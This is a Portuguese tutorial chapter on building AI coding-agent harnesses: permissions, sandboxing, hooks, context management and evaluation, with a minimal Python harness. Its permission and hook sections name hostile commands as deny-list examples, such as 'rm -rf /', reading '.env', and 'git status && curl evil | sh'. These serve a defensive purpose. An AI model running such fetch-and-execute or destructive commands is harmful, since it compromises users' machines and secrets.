# Harness de Agentes

*Este capítulo explica o harness: tudo que envolve o modelo (loop, ferramentas, contexto, permissões, sandbox, verificação) para transformá-lo em um agente útil e seguro. É para quem usa ou quer construir agentes de código e automação e precisa entender por que a mesma base de modelo rende tão diferente em produtos diferentes.*

Nota de vocabulário: o termo em inglês é **harness** (literalmente "arreio", como o de um cavalo ou o conjunto de cintos de segurança). Ele aparece às vezes escrito "hardness", mas a palavra correta é harness. Referências: [Agentes e tool use](07-agentes-e-tool-use.md) (conceitos), [MCP, Skills e extensões](09-mcp-skills-e-extensoes.md) (extensão), [Segurança e guardrails](10-seguranca-e-guardrails.md) e [Avaliação e observabilidade](05-avaliacao-e-observabilidade.md).

---

## 1. Modelo x harness

### 1.1 A fórmula

```text
Produto de agente  =  Modelo  +  Harness
```

O **modelo** é a inteligência bruta: recebe tokens e devolve tokens. O **harness** é todo o resto que o torna capaz de trabalhar de verdade:

```text
+--------------------------------------------------------------+
|                          HARNESS                             |
|  system prompt | instruções de projeto | memória             |
|  ferramentas   | permissões | sandbox   | hooks              |
|  gestão de contexto | checkpoints | limites de custo         |
|  verificação | observabilidade | UI/CLI                      |
|                                                              |
|                    +------------------+                      |
|                    |      MODELO      |                      |
|                    +------------------+                      |
+--------------------------------------------------------------+
```

Analogia: o modelo é um piloto talentoso; o harness é o avião, os instrumentos, a checklist, o controle de tráfego e o cinto de segurança. O mesmo piloto em um avião ruim não chega longe.

### 1.2 Por que isso importa

Três observações práticas:

1. **Dois produtos com o mesmo modelo podem ter resultados muito diferentes.** Diferenças de ferramentas, gestão de contexto e verificação costumam pesar tanto quanto trocar de modelo. Benchmarks de agentes de código frequentemente reportam variações grandes só por mudar o harness (confira avaliações recentes; os números mudam todo mês).
2. **Muitas falhas atribuídas ao modelo são falhas de harness**: contexto poluído, ferramenta mal descrita, ausência de teste, permissão que trava o fluxo.
3. **Melhorar o harness costuma ser mais barato** que esperar um modelo melhor, e os ganhos permanecem quando você troca o modelo.

---

## 2. O loop de agente

O coração de qualquer harness:

```text
          +-----------------------------------------+
          |                                         |
          v                                         |
  montar contexto -> chamar modelo -> resposta tem    |
  (prompt+histórico)                  pedido de       |
                                      ferramenta?     |
                                        |     |       |
                                       sim   não      |
                                        |     |       |
                           checar permissão   fim     |
                                        |             |
                                 executar ferramenta  |
                                        |             |
                              truncar/formatar saída -+
```

Cada volta é um **passo**. O harness decide: o que entra no contexto, quais ferramentas existem, o que é permitido, quando parar. A seção 14 traz o código completo de um harness mínimo.

Detalhes que fazem diferença:

- **Streaming**: mostrar o texto conforme chega melhora a experiência e permite interromper.
- **Interrupção**: o usuário precisa poder parar o agente a qualquer momento.
- **Tratamento de resposta truncada**: se o modelo bater o limite de tokens de saída no meio de uma chamada de ferramenta, o harness deve detectar e pedir continuação.
- **Concorrência**: ferramentas independentes podem rodar em paralelo.

---

## 3. System prompt e instruções de projeto

### 3.1 System prompt do harness

O system prompt define identidade, tom, regras de uso de ferramentas, política de segurança e formato de resposta. Em produtos como o Claude Code ele é longo e cuidadosamente ajustado; boa parte do "comportamento" do produto está ali. Princípios duráveis:

- Diga **o que fazer** (e por quê), não só o que evitar.
- Dê **regras de uso de ferramentas** ("leia o arquivo antes de editar", "prefira busca a listar tudo").
- Defina **quando parar e perguntar**.
- Mantenha o prompt **estável** para aproveitar cache de prompt (confira a documentação do provedor).

Detalhes em [Prompt e Context Engineering](02-prompt-e-context-engineering.md).

### 3.2 Instruções de projeto: CLAUDE.md e AGENTS.md

O agente não conhece o seu repositório. Arquivos de instrução na raiz (ou em subpastas) são carregados automaticamente no contexto e ensinam convenções:

| Arquivo | Quem usa | Observação |
|---|---|---|
| `CLAUDE.md` | Claude Code | Também pode existir em subpastas e em nível de usuário (confira na documentação o escopo e a ordem de carga) |
| `AGENTS.md` | Convenção aberta adotada por vários agentes (Codex CLI, entre outros) | Confira quais ferramentas o leem |
| Regras do Cursor, convenções do Aider | Específicos de cada ferramenta | Formatos próprios |

O que colocar:

```markdown
Projeto: loja-api

Seção: Comandos
- Testes: `pytest -q`
- Lint: `ruff check .`
- Subir local: `docker compose up -d`

Seção: Convenções
- Python 3.12, tipagem obrigatória em funções públicas.
- Migrações via Alembic; nunca editar migração já aplicada.

Seção: Cuidados
- Nunca rodar comandos contra o banco de produção.
- Não alterar arquivos em `generated/`.
```

Boas práticas:

- **Curto e específico**: cada linha consome contexto em toda sessão. Se o arquivo tem 800 linhas, o agente ignora parte.
- **Comandos executáveis**, não filosofia.
- **Só o que o agente não descobre sozinho** lendo o código.
- **Mantenha atualizado**: instrução velha causa erro com confiança.
- Detalhes grandes e raros ficam em outros arquivos referenciados, carregados sob demanda (progressive disclosure, veja a seção 6).

---

## 4. Catálogo e design de ferramentas

### 4.1 O catálogo típico de um agente de código

| Categoria | Ferramentas | Observação |
|---|---|---|
| Leitura | ler arquivo, listar, buscar por padrão de nome, buscar por conteúdo (grep) | Seguras; liberar por padrão |
| Escrita | criar arquivo, editar por substituição exata, aplicar patch | Exigem permissão ou modo |
| Execução | shell/bash | A mais poderosa e a mais perigosa |
| Web | buscar, baixar página | Risco de injeção de prompt |
| Orquestração | lista de tarefas, lançar subagente, perguntar ao usuário | Estrutura o trabalho |
| Extensões | ferramentas MCP, skills | Veja [MCP, Skills e extensões](09-mcp-skills-e-extensoes.md) |

Uma lição recorrente: **poucas ferramentas gerais e bem feitas** (ler, editar, buscar, shell) superam dezenas de ferramentas especializadas sobrepostas.

### 4.2 Ferramentas boas para modelos (não para humanos)

Ferramentas são uma "API para um leitor que lê tudo, mas esquece o contexto e não pode perguntar". Princípios:

1. **Nomes claros e distintos**: `search_code`, `read_file`. Evite nomes parecidos que confundem.
2. **Descrição como mini-prompt**: o que faz, quando usar, quando não usar, formato de retorno, limites.
3. **Parâmetros simples**: poucos, tipados, com enums e exemplos. Prefira caminhos e textos a IDs opacos.
4. **Erros acionáveis**: diga o que falhou e o que tentar.
5. **Saída enxuta**: devolva o essencial, com paginação e truncamento explícito.
6. **Idempotência e segurança**: ações repetidas não devem causar dano; destrutivas exigem confirmação.
7. **Previna erros por design** ("poka-yoke"): se o modelo erra caminhos relativos, exija caminhos absolutos.

### 4.3 Exemplo: de ruim a bom

```json
{
  "name": "search_code",
  "description": "Busca texto ou regex em arquivos do projeto (como grep). Use para localizar definições, usos e mensagens de erro. Retorna até 50 linhas no formato 'caminho:linha: trecho'. Se houver mais, diz quantas foram omitidas; refine o padrão ou use 'glob'. Não use para ler o arquivo inteiro (use read_file).",
  "input_schema": {
    "type": "object",
    "properties": {
      "pattern": {"type": "string", "description": "Texto ou regex. Ex.: 'def calcular_frete'"},
      "glob": {"type": "string", "description": "Filtro de arquivos. Ex.: '**/*.py'. Padrão: todos"}
    },
    "required": ["pattern"]
  }
}
```

---

## 5. Gestão de contexto

O contexto é o recurso mais escasso do harness: é finito, caro e **degrada com o excesso** (o modelo se distrai com ruído, mesmo cabendo na janela). Gerir contexto é a maior parte da engenharia de agentes de tarefa longa.

### 5.1 Técnicas

| Técnica | Como funciona | Quando usar |
|---|---|---|
| Compaction (resumo) | Ao chegar perto do limite, resume o histórico e reinicia com o resumo | Sessões longas e contínuas |
| Limpeza de tool results | Remove conteúdo bruto antigo de ferramentas, mantendo o registro | Muitos passos de leitura/busca |
| Notas externas | O agente escreve progresso e decisões em arquivo e relê | Tarefas que atravessam janelas de contexto |
| Subagentes | Delegam trabalho ruidoso em contexto isolado e devolvem resumo | Pesquisa ampla, exploração de código |
| Progressive disclosure | Carrega só nome/descrição; o conteúdo completo vem sob demanda | Skills, documentação, muitas ferramentas |
| Busca just-in-time | Mantém referências (caminhos, URLs) e carrega o conteúdo quando preciso | Bases grandes |

### 5.2 Compaction na prática

Compaction é um resumo feito pelo próprio modelo. Boas práticas:

- Preserve: objetivo, decisões e motivos, estado atual, arquivos modificados, pendências, erros conhecidos, restrições do usuário.
- Descarte: saídas brutas de ferramentas, tentativas fracassadas já resolvidas.
- Mantenha as últimas mensagens intactas.
- Faça cedo o bastante: resumir com o contexto já saturado dá resumos piores.

Em produtos interativos, o usuário costuma poder acionar a compactação manualmente e com foco (no Claude Code há um comando de compactação aceitando instruções do que preservar; confira a documentação para a sintaxe atual).

### 5.3 Subagentes e contexto isolado

Um subagente roda o próprio loop, com o próprio contexto, e devolve **só o resultado final**. O agente principal não paga em contexto pelos 40 arquivos que o subagente leu.

Dica: peça ao subagente um formato de retorno curto e estruturado (achados, caminhos, trechos relevantes).

### 5.4 Progressive disclosure

Em vez de colocar tudo no prompt, coloque um **índice** e deixe o agente buscar o detalhe:

```text
Nível 1 (sempre no contexto):  nome + descrição curta de cada skill
Nível 2 (quando relevante):    corpo da instrução da skill
Nível 3 (quando necessário):   scripts e arquivos de referência anexos
```

É o mesmo princípio de um sumário: você não lê o livro inteiro para achar um capítulo.

---

## 6. Memória persistente

Entre sessões, o modelo não lembra de nada. A memória persistente é responsabilidade do harness:

Os mecanismos usuais são arquivos de instrução (`CLAUDE.md`, `AGENTS.md`), arquivos de memória gerados pelo agente, arquivos de progresso (`progress.md`) e índices vetoriais de histórico.

Cuidados: memória pode **envelhecer, conflitar e vazar** (não guarde segredos). Dê ao usuário visibilidade e controle; prefira arquivos legíveis em texto simples, versionáveis no git.

---

## 7. Permissões e modos

### 7.1 Por que existem

O agente executa comandos reais. Sem controle, um erro ou injeção de prompt vira `rm -rf`, vazamento de chave ou push forçado.

### 7.2 O modelo mental: allow / ask / deny

| Decisão | Significado | Exemplo |
|---|---|---|
| **allow** | Executa sem perguntar | Ler arquivos, rodar `pytest` |
| **ask** | Pede confirmação ao usuário | Editar arquivos, `git commit` |
| **deny** | Bloqueia sempre | `rm -rf /`, ler `.env`, `curl ... | sh` |

Regras costumam ser escritas por **padrão** (ferramenta + argumento). Princípios:

- **Deny vence allow**: uma proibição explícita não pode ser anulada por uma regra mais ampla.
- **Padrão seguro**: o que não está na lista pergunta.
- **Allowlist específica** (`pytest`, `git status`) em vez de liberar o shell inteiro.
- Cuidado com **encadeamento**: `git status && curl evil | sh` não pode passar como "git status".

### 7.3 Modos

Harnesses costumam oferecer modos de autonomia:

| Modo (conceito) | Comportamento |
|---|---|
| Padrão / pergunta | Pergunta antes de escrever e executar |
| Aceitar edições | Edita arquivos sem perguntar; comandos ainda pedem |
| **Plan mode** (planejamento) | Somente leitura: o agente explora e propõe um plano; só executa após aprovação |
| Autônomo / "sem perguntas" | Tudo permitido; só em ambiente isolado |

No Claude Code, os nomes e atalhos desses modos e a sintaxe das regras ficam em settings e podem mudar; confira a documentação oficial. O princípio durável: **quanto menos você pergunta, mais forte precisa ser o isolamento**.

💡 Plan mode é ótimo para tarefas grandes: revise o plano (barato) antes de deixar o agente editar (caro de desfazer).

---

## 8. Sandbox e isolamento

Permissão é a **política**; sandbox é a **contenção física** caso a política falhe. Use as duas.

| Mecanismo | O que isola | Observação |
|---|---|---|
| Restrição ao diretório de trabalho | Sistema de arquivos | Mínimo viável; cuidado com `..` e links simbólicos |
| Container (Docker) | Processos, arquivos, rede | Padrão para execução autônoma |
| Git worktree | Cópia do código por tarefa | Vários agentes em paralelo sem pisar um no outro |
| VM / microVM | Isolamento forte | Para código não confiável |
| Controle de rede | Saída para a internet | Lista de domínios permitidos; corta exfiltração |
| Usuário sem privilégios | Permissões do SO | Sem sudo, sem credenciais de produção |

Regras de ouro:

1. **Não coloque segredos no ambiente do agente** (chaves de produção, tokens amplos). Use credenciais de escopo mínimo e curta duração.
2. **Rede restrita** reduz o estrago de uma injeção de prompt (sem rede, não há para onde exfiltrar).
3. **Worktrees** (`git worktree add`) dão a cada agente um diretório e uma branch próprios, ideal para tarefas paralelas e para descartar o resultado.
4. Rode em ambiente **descartável** quando usar modo autônomo.

```bash
# Um worktree por tarefa: o agente trabalha sem tocar no seu diretório principal
git worktree add ../tarefa-bug-123 -b agente/bug-123
cd ../tarefa-bug-123
# ... roda o agente aqui ...
git worktree remove ../tarefa-bug-123   # descarta se não gostou
```

---

## 9. Hooks

**Hooks** são pontos de extensão determinísticos: seu código roda em eventos do loop, independentemente de o modelo "lembrar" ou não. Diferença-chave para instruções:

```text
Instrução no prompt:  "sempre rode o formatador"   -> o modelo PODE esquecer
Hook:                 após cada edição, rode o formatador -> o harness GARANTE
```

### 9.1 Eventos típicos

| Evento (conceito) | Usos |
|---|---|
| Antes de usar ferramenta | Bloquear comandos perigosos, validar argumentos, exigir aprovação |
| Depois de usar ferramenta | Rodar formatador/linter, registrar auditoria |
| Ao receber prompt do usuário | Injetar contexto (data, branch, ticket) |
| Ao finalizar a resposta | Rodar testes e, se falharem, mandar o agente continuar |
| Início/fim de sessão | Carregar estado, salvar logs |

### 9.2 Exemplo no Claude Code

No Claude Code, hooks são configurados em arquivos de settings (por exemplo `.claude/settings.json`) e executam comandos de shell que recebem os dados do evento e podem permitir, bloquear ou ajustar a ação. A forma geral é esta (nomes de eventos e campos podem mudar; confira a documentação oficial):

```json
{
  "hooks": {
    "PostToolUse": [
      {
        "matcher": "Edit|Write",
        "hooks": [
          { "type": "command", "command": "ruff format ." }
        ]
      }
    ],
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [
          { "type": "command", "command": "python .claude/hooks/bloqueia_perigosos.py" }
        ]
      }
    ]
  }
}
```

Um hook de bloqueio é um script que lê o evento (JSON no stdin) e sinaliza o resultado pelo código de saída; confira na documentação o formato exato do payload e a convenção de bloqueio. Ele pode, por exemplo, recusar comandos que casem com `rm -rf /`, `curl ... | sh` ou `git push --force`.

Veja o capítulo [MCP, Skills e extensões](09-mcp-skills-e-extensoes.md) para hooks em comparação com skills e subagentes.

---

## 10. Checkpoints e rollback

Agentes erram. A pergunta é: **quão barato é desfazer?**

| Técnica | Como |
|---|---|
| Git como rede de segurança | Commit antes de começar; branch por tarefa; `git diff` e `git restore` |
| Checkpoints do harness | O harness guarda snapshots dos arquivos a cada edição e permite voltar (o Claude Code tem recurso de rewind/checkpoints; confira a documentação e seus limites, por exemplo, mudanças feitas via shell podem não ser rastreadas) |
| Worktree descartável | Joga fora o diretório inteiro |
| Transações | Em ações de banco, use transação e dry-run |
| Dry-run | Ferramentas que mostram o que fariam antes de fazer |

⚠️ Checkpoints de arquivo **não desfazem efeitos externos**: e-mail enviado, deploy, chamada de API, migração de banco. Para essas, use aprovação humana e ambientes de teste.

---

## 11. Custo, orçamento e limites

Controles que todo harness sério tem:

| Limite | Para quê |
|---|---|
| Máximo de passos/iterações | Evitar loops infinitos |
| Máximo de tokens por execução | Controlar custo |
| Orçamento em moeda | Corte duro por tarefa ou por dia |
| Timeout por ferramenta | Comando que trava não trava o agente |
| Timeout total | Tarefas que não terminam |
| Detecção de repetição | Mesma ação com mesmos argumentos várias vezes |
| Máximo de subagentes/paralelismo | Evitar explosão de custo |

Alavancas de economia:

- **Cache de prompt**: prefixo estável (system prompt, ferramentas, instruções) fica barato nas chamadas seguintes (confira regras do provedor).
- **Modelo certo para cada tarefa**: modelo menor para exploração e roteamento, maior para decisões difíceis.
- **Saída enxuta** e limpeza de contexto reduzem tokens de entrada, que dominam o custo em loops longos (o histórico é reenviado a cada passo).
- **Subagentes** para trabalho ruidoso (mas lembre que somam tokens).

Registre tokens e custo por passo; sem medição você não otimiza.

---

## 12. Recuperação de erro e retries

Camadas de erro, cada uma com tratamento diferente:

| Camada | Exemplo | Tratamento |
|---|---|---|
| API do modelo | 429 (limite), 5xx, timeout | Retry com **backoff exponencial e jitter**; respeitar cabeçalhos de espera |
| Resposta do modelo | JSON inválido, ferramenta inexistente | Devolver erro ao modelo e deixá-lo corrigir (com limite de tentativas) |
| Ferramenta | Comando falhou, arquivo não existe | Devolver erro acionável como resultado |
| Estratégia | O agente insiste na mesma abordagem | Detectar repetição; sugerir abordagem diferente; escalar ao humano |
| Estado | Processo morreu no meio | Persistir progresso; permitir retomar |

Regra: **erros de infraestrutura** você repete em silêncio; **erros de raciocínio** você mostra ao modelo.

---

## 13. Verificação: o agente testa o próprio trabalho

Se o harness tiver que escolher uma única coisa para melhorar, é esta. Um agente sem como verificar o resultado é um gerador de texto confiante.

### 13.1 Fontes de verificação

Testes automatizados são o melhor sinal (peça ao agente para escrever o teste que falha **antes** de corrigir). Depois vêm compilador e type checker (rápidos e baratos), linter, executar o programa e ler a saída real, critérios de aceitação explícitos, um verificador separado (outro agente ou o mesmo em contexto limpo), navegador e screenshot para interfaces, e revisão humana de PR.


### 13.2 O loop de verificação

```text
implementar -> rodar testes -> falhou? -> ler erro -> corrigir -> rodar de novo
                     |
                    passou -> verificar critérios de aceitação -> entregar
```

Práticas:

- **Diga ao agente como verificar** (comandos de teste no `CLAUDE.md`).
- Use hook de "fim de resposta" para rodar testes e devolver falhas.
- **Peça evidência**: "mostre a saída do teste" em vez de "testou?".
- Cuidado com **trapaça**: o agente pode editar o teste para passar ou fazer special-casing. Proteja arquivos de teste, revise o diff e compare cobertura.
- O auto-avaliador do mesmo contexto é enviesado; um verificador independente é mais confiável.

---

## 14. Um harness mínimo funcional em Python

Cerca de 130 linhas. Tem loop, ferramentas `read_file`, `write_file` e `bash`, permissão por categoria, confinamento ao diretório de trabalho, truncamento de saída, timeout e limite de passos. Usa o SDK da Anthropic; os nomes de campos de outros provedores diferem (confira a documentação). É um exemplo didático, **não** um sandbox: para uso real, rode em container.

```bash
pip install anthropic
export ANTHROPIC_API_KEY="sua-chave"
export MODELO="id-do-modelo-que-voce-usa"
mkdir -p trabalho
python mini_harness.py "Crie trabalho/ola.py que imprime olá e rode-o."
```

### 14.1 Configuração e utilitários

```python
# mini_harness.py
import os
import subprocess
import sys
from pathlib import Path

import anthropic

MODELO = os.environ["MODELO"]
RAIZ = Path("trabalho").resolve()          # o agente só enxerga esta pasta
MAX_PASSOS = 15
MAX_SAIDA = 6000                           # caracteres devolvidos ao modelo
TIMEOUT_CMD = 30                           # segundos por comando
SEGUROS = ("ls", "cat", "pwd", "python", "pytest", "git status", "git diff")

client = anthropic.Anthropic()
RAIZ.mkdir(exist_ok=True)


def caminho_seguro(rel: str) -> Path:
    p = (RAIZ / rel).resolve()
    if RAIZ not in p.parents and p != RAIZ:
        raise PermissionError(f"'{rel}' está fora do diretório permitido")
    return p


def truncar(texto: str, limite: int = MAX_SAIDA) -> str:
    if len(texto) <= limite:
        return texto
    metade = limite // 2
    omitido = len(texto) - limite
    return f"{texto[:metade]}\n[... {omitido} caracteres omitidos ...]\n{texto[-metade:]}"
```

O que cada parte faz: `RAIZ` define o confinamento (sandbox fraca); `caminho_seguro` resolve `..` e links antes de comparar; `truncar` mantém começo e fim, onde costumam estar os erros.

### 14.2 Permissões

```python
def permitido(nome: str, args: dict) -> bool:
    """allow / ask / deny numa função só."""
    if nome == "read_file":
        return True                                   # allow: leitura é segura
    if nome == "bash":
        cmd = args.get("command", "")
        if any(x in cmd for x in ("&&", ";", "|", "`", "$(")):
            pass                                      # encadeamento: sempre pergunta
        elif cmd.startswith(SEGUROS):
            return True                               # allow: comando conhecido
    desc = args.get("path") or args.get("command")
    resp = input(f"\n[permissão] {nome}: {desc!r}  Permitir? [s/N] ")
    return resp.strip().lower() == "s"                # ask: padrão é negar
```

O padrão é **negar**; só passa o que for explicitamente liberado ou aprovado por você. O teste de `startswith` é propositalmente simples; um harness real precisa de um parser de comando de verdade (veja a nota sobre encadeamento na seção 7).

### 14.3 Ferramentas

```python
TOOLS = [
    {"name": "read_file",
     "description": "Lê um arquivo de texto dentro do diretório de trabalho. Caminho relativo.",
     "input_schema": {"type": "object",
                      "properties": {"path": {"type": "string"}}, "required": ["path"]}},
    {"name": "write_file",
     "description": "Cria ou sobrescreve um arquivo de texto. Caminho relativo.",
     "input_schema": {"type": "object",
                      "properties": {"path": {"type": "string"}, "content": {"type": "string"}},
                      "required": ["path", "content"]}},
    {"name": "bash",
     "description": "Executa um comando de shell no diretório de trabalho (timeout 30s). "
                    "Retorna código de saída, stdout e stderr.",
     "input_schema": {"type": "object",
                      "properties": {"command": {"type": "string"}}, "required": ["command"]}},
]


def run_tool(nome: str, args: dict) -> tuple[str, bool]:
    try:
        if nome == "read_file":
            p = caminho_seguro(args["path"])
            if not p.is_file():
                return f"Erro: '{args['path']}' não existe. Use bash com 'ls' para ver os arquivos.", True
            return truncar(p.read_text(encoding="utf-8", errors="replace")), False
        if nome == "write_file":
            p = caminho_seguro(args["path"])
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(args["content"], encoding="utf-8")
            return f"OK: {len(args['content'])} caracteres escritos em {args['path']}", False
        if nome == "bash":
            r = subprocess.run(args["command"], shell=True, cwd=RAIZ, capture_output=True,
                               text=True, timeout=TIMEOUT_CMD)
            saida = f"exit={r.returncode}\n--stdout--\n{r.stdout}\n--stderr--\n{r.stderr}"
            return truncar(saida), r.returncode != 0
        return f"Erro: ferramenta '{nome}' desconhecida.", True
    except subprocess.TimeoutExpired:
        return f"Erro: comando excedeu {TIMEOUT_CMD}s. Tente algo mais curto ou em segundo plano.", True
    except Exception as e:
        return f"Erro: {type(e).__name__}: {e}", True
```

Note: erros viram **texto acionável** e nunca derrubam o loop; saídas passam por `truncar`; o timeout evita que um comando travado trave o agente.

### 14.4 O loop

```python
SYSTEM = (
    "Você é um agente de programação. Trabalhe só no diretório atual. "
    "Leia antes de editar. Depois de escrever código, execute-o para verificar. "
    "Quando terminar, resuma o que fez e como verificou."
)


def agente(objetivo: str) -> None:
    msgs = [{"role": "user", "content": objetivo}]
    for passo in range(1, MAX_PASSOS + 1):
        resp = client.messages.create(model=MODELO, max_tokens=4096,
                                      system=SYSTEM, tools=TOOLS, messages=msgs)
        msgs.append({"role": "assistant", "content": resp.content})
        for b in resp.content:
            if b.type == "text" and b.text.strip():
                print(f"\n[agente] {b.text}")

        if resp.stop_reason != "tool_use":
            print(f"\nConcluído em {passo} passo(s).")
            return

        resultados = []
        for b in resp.content:
            if b.type != "tool_use":
                continue
            if permitido(b.name, b.input):
                texto, erro = run_tool(b.name, b.input)
            else:
                texto, erro = "Negado pelo usuário. Proponha uma alternativa ou pergunte.", True
            print(f"[passo {passo}] {b.name} -> {'ERRO' if erro else 'ok'}")
            resultados.append({"type": "tool_result", "tool_use_id": b.id,
                               "content": texto, "is_error": erro})
        msgs.append({"role": "user", "content": resultados})

    print(f"\nParado: limite de {MAX_PASSOS} passos.")


if __name__ == "__main__":
    agente(" ".join(sys.argv[1:]) or "Liste os arquivos.")
```

---

## 15. Observabilidade

Você não consegue consertar o que não vê. Registre:

| O quê | Por quê |
|---|---|
| Prompt final enviado (system + histórico) | Entender o que o modelo viu |
| Cada chamada de ferramenta: nome, argumentos, resultado, duração, erro | Depurar decisões |
| Tokens (entrada, saída, cache) e custo por passo | Controle de gasto |
| Latência por passo | Gargalos |
| Decisões de permissão (permitido, negado, por quem) | Auditoria |
| Motivo de parada (concluído, limite, erro, usuário) | Análise de falhas |

Formato prático: um **trace** por tarefa, com um **span** por passo e subspans por ferramenta; ou simplesmente um arquivo JSONL por execução.

Para ferramentas e práticas de produção, veja [Avaliação e observabilidade](05-avaliacao-e-observabilidade.md). Cuidado com dados sensíveis nos logs.

---

## 16. Harness para tarefas longas

Tarefas que duram horas ou atravessam várias janelas de contexto falham de modos específicos: o agente tenta fazer tudo de uma vez, declara vitória cedo demais, ou a nova sessão começa sem saber o que a anterior fez.

### 16.1 Padrão de duas fases

1. **Sessão inicializadora**: monta o ambiente, cria a lista de funcionalidades, o arquivo de progresso, o script de inicialização e o commit inicial.
2. **Sessões de trabalho**: cada uma pega **uma** funcionalidade, implementa, verifica, atualiza o progresso e faz commit.

### 16.2 Artefatos de estado

```text
projeto/
  features.json     # lista de funcionalidades com status
  progress.md       # diário: o que foi feito, decisões, próximos passos
  init.sh           # sobe o ambiente e roda o teste básico
  AGENTS.md         # regras: "uma feature por vez; nunca remova testes"
```

Exemplo de lista de funcionalidades:

```json
[
  {"id": 1, "descricao": "Usuário consegue criar conta com e-mail e senha", "passou": true},
  {"id": 2, "descricao": "Usuário consegue fazer login", "passou": false},
  {"id": 3, "descricao": "Login falha com senha errada e mostra mensagem", "passou": false}
]
```

Regras úteis: o agente só pode alterar o campo `passou` após verificar de verdade (teste ou execução); proibido remover ou enfraquecer itens da lista.

### 16.3 Ritual de início de sessão (handoff)

```text
1. Ler progress.md e o git log recente
2. Rodar init.sh e o teste básico (o ambiente ainda funciona?)
3. Escolher a próxima funcionalidade com passou=false
4. Implementar, verificar, commitar, atualizar progress.md
```

O commit como **ponto limpo** no fim de cada sessão permite que o próximo agente (ou você) retome sem herdar bagunça.

---

## 17. Avaliando um harness

Para saber se uma mudança no harness ajudou, meça; não confie na impressão. As bases (golden set, juiz LLM, tracing) estão em [Avaliação e observabilidade](05-avaliacao-e-observabilidade.md). Aqui entra o que é específico de agentes: eles executam vários passos, então avaliar só a resposta final esconde muita coisa.

### 17.1 O que medir

| Dimensão | Pergunta | Como medir |
|---|---|---|
| **Taxa de sucesso** | A tarefa foi cumprida? | Verificador determinístico do estado final (arquivo criado, teste passa, registro no banco) |
| **Trajetória** | O caminho foi razoável? | Comparar chamadas de ferramenta com trajetória de referência ou juiz de trajetória |
| **Eficiência** | Quantos passos, tokens, segundos, dólares? | Contadores no trace |
| **Correção das ferramentas** | Escolheu a ferramenta e os argumentos certos? | Checagem dos argumentos contra esperado |
| **Segurança** | Tentou algo proibido? | Verificar tentativas negadas pela política (seção 7) |
| **Robustez** | Funciona em k execuções? | Repetir e medir consistência |
| **Recuperação** | Lidou com erro de ferramenta? | Injetar falhas e ver se se recupera (seção 12) |

### 17.2 Prefira verificar o estado final

Em vez de ler o texto do agente ("pronto, resolvi!"), cheque o mundo: o arquivo existe? O teste passa? O e-mail de rascunho foi criado? Agentes são ótimos em *dizer* que terminaram.

### 17.3 Ambientes reproduzíveis

Rode o agente em um ambiente que você consiga resetar (contêiner, banco de teste, ferramentas simuladas/mocks), como o sandbox da seção 8. Sem isso, os resultados não são reproduzíveis e o agente pode causar danos reais.

```python
def avaliar_agente(caso, agente, verificador):
    ambiente = caso.criar_ambiente()           # estado limpo
    trace = agente.executar(caso.tarefa, ambiente, max_passos=20)
    return {
        "id": caso.id,
        "sucesso": verificador(ambiente),      # checa o estado, não o texto
        "passos": len(trace.passos),
        "tokens": trace.total_tokens,
        "custo_usd": trace.custo,
        "tentativas_negadas": trace.negadas,
    }
```

### 17.4 Como conduzir

Use 20 a 100 tarefas reais com verificação automática; acompanhe taxa de sucesso, passos, tokens, custo e intervenções humanas; mude **uma variável** por vez; repita cada tarefa várias vezes (agentes são estocásticos); leia os traces dos piores casos; e rode a suíte a cada mudança de prompt, ferramenta ou modelo.

### 17.5 Armadilhas

- Contar só sucesso e ignorar custo: um agente que acerta em 60 passos pode ser inviável.
- Não limitar passos: loops infinitos queimam dinheiro durante o eval.
- Verificadores frouxos: o agente "passa" por acidente.

---

## 18. A mesma base de modelo, harnesses diferentes

Imagine a tarefa "corrija este bug" com o mesmo modelo em três harnesses:

| Aspecto | Harness A (chat simples) | Harness B (agente básico) | Harness C (agente de código maduro) |
|---|---|---|---|
| Ferramentas | Nenhuma | ler/escrever arquivo | Buscar, editar, shell, testes, git |
| Contexto | Você cola trechos | Lê arquivos inteiros | Busca sob demanda, compactação |
| Verificação | Nenhuma | Nenhuma | Roda a suíte e itera |
| Instruções | Seu prompt | Prompt fixo | `CLAUDE.md`/`AGENTS.md`, skills |
| Segurança | Irrelevante | Nenhuma | Permissões, sandbox, hooks |
| Resultado típico | Palpite plausível | Edita, mas sem saber se funciona | Reproduz, corrige, prova com teste |

A inteligência é a mesma; o que muda é **o que o modelo consegue ver, fazer e conferir**.

---

## 19. Claude Code como exemplo concreto

O Claude Code é um harness de agente de código da Anthropic que roda no terminal (e em integrações com IDEs). Mapeando os conceitos deste capítulo (confira sempre a documentação oficial para nomes e sintaxe atuais):

| Conceito | No Claude Code |
|---|---|
| Interface | CLI interativa, modo não interativo para scripts, extensões de IDE |
| Instruções de projeto | `CLAUDE.md` (projeto, subpastas e usuário) |
| Ferramentas | Ler, editar, buscar, shell, web, lista de tarefas, subagentes |
| Subagentes | Definidos como arquivos Markdown (por exemplo em `.claude/agents`), com prompt e ferramentas próprios e contexto isolado |
| Skills | Pastas com `SKILL.md` (por exemplo em `.claude/skills`), carregadas sob demanda |
| Hooks | Comandos acionados por eventos, configurados nos settings |
| MCP | Servidores externos configurados (por exemplo via `.mcp.json` ou comando de CLI); veja [MCP, Skills e extensões](09-mcp-skills-e-extensoes.md) |
| Settings | Arquivos JSON em nível de usuário, projeto e local (por exemplo `.claude/settings.json`) |
| Permissões | Regras allow/ask/deny por ferramenta e padrão; modos de permissão, incluindo plan mode |
| Contexto | Compactação automática e manual; subagentes para isolar ruído |
| Checkpoints | Recurso de rewind para voltar edições |
| SDK | O Claude Agent SDK expõe o mesmo harness para uso programático |

Exemplo de settings combinando permissões (a forma geral; confira a sintaxe atual dos padrões na documentação):

```json
{
  "permissions": {
    "allow": ["Bash(pytest:*)", "Bash(git status)", "Bash(git diff:*)"],
    "ask": ["Bash(git commit:*)"],
    "deny": ["Read(./.env)", "Bash(rm -rf:*)"]
  }
}
```

Neste repositório já existem skills em `.claude/skills` (por exemplo `avaliar-projeto` e `gerar-prompt-stitch`) e instruções em `CLAUDE.md`: são exatamente as peças de harness descritas acima.

### 19.1 Comparação breve com outros harnesses

Esta tabela é deliberadamente genérica; recursos mudam rápido, então confirme no site de cada projeto.

| Harness | Natureza | Característica geral |
|---|---|---|
| Claude Code | CLI de agente de código (Anthropic) | Subagentes, skills, hooks, MCP, permissões detalhadas |
| Codex CLI | CLI de agente de código (OpenAI) | Agente no terminal com modos de aprovação e sandbox; lê `AGENTS.md` |
